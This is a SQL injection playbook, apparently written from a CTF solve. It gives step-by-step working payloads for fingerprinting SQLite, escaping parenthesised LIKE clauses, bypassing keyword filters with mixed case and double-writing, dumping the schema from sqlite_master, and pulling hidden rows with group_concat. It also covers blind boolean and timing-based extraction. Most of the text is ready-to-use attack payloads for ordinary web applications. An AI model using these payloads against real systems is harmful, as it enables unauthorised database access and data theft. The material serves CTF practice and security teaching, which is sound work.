# SQLi playbook (incl. filtered UNION & blind)

Worked flow, mirrors the BroncoCTF "Forbidden Archives" solve (SQLite, paren-wrapped multi-column LIKE, case-specific keyword filter).

## Step 1 — confirm & fingerprint
```
?q=x'        → error?      (odd quote)
?q=x''       → healed?     ⇒ string-context SQLi
```
Read the error: `near "s": syntax error` ⇒ **SQLite**, and the leftover reveals `... LIKE '%<input>%'`.

## Step 2 — learn the injection context
Inject `UNION` and read the failure:
- `near "UNION"` (syntax, not count) ⇒ you're **inside parentheses** → prepend `)`.
- `... do not have the same number of result columns` ⇒ context is fine, fix **column count**.
- keyword vanished / mangled ⇒ **filter** → characterize (reference/filter-bypass.md).

## Step 3 — beat the filter (if any)
Send the blocked token, read it back:
- `UNION`→gone but `UnIoN`→survives ⇒ **case-sensitive** → use mixed case everywhere (`UnIoN SeLeCt FrOm WhErE`).
- strips substring `or` (`world`→`wld`) ⇒ **never type `or`**; avoid columns containing it (skip `auth**or**`), use another column.
- single-pass strip ⇒ **double-write** (`UNunionION`).

## Step 4 — column count & reflected column
```
zzz') UnIoN SeLeCt 1,2,3-- -     ← bump count until it renders a row
```
Note which numbers appear on the page → those columns are your output channels.

## Step 5 — schema
**SQLite:**
```sql
zzz') UnIoN SeLeCt replace(sql,char(10),' '),2,3 FrOm sqlite_master WhErE type='table'-- -
```
**MySQL/PG:** `information_schema.tables` then `.columns`.
Spot the tell-tale column: `is_secret`, `is_admin`, `hidden`, `flag`, `secret`.

## Step 6 — take the flag
```sql
zzz') UnIoN SeLeCt group_concat(title,' :: '),id,group_concat(description,' :: ')
      FrOm books WhErE is_secret=1-- -
```
`group_concat`/`string_agg` grabs all rows in one request. Put the juicy data in the reflected columns.

## Blind fallback (no output channel)
When only a boolean (page differs) or timing is observable:
```
' AND substr((SELECT description FROM books WHERE is_secret=1 LIMIT 1),{i},1)='{c}'-- -
```
Binary-search each position; `scripts/inject.py --blind` drives it. Time-based: swap the predicate for `AND CASE WHEN (cond) THEN <slow> ELSE 0 END` and measure.

## Gotchas
- Comment `-- ` needs the trailing space (MySQL); or balance instead of commenting.
- URL-encode the whole payload — a raw `&`/`#`/space corrupts it.
- Newlines truncate HTML greps — `replace(...,char(10),' ')`.
- The "no results" text may hide a swallowed error — force a real error to be sure.
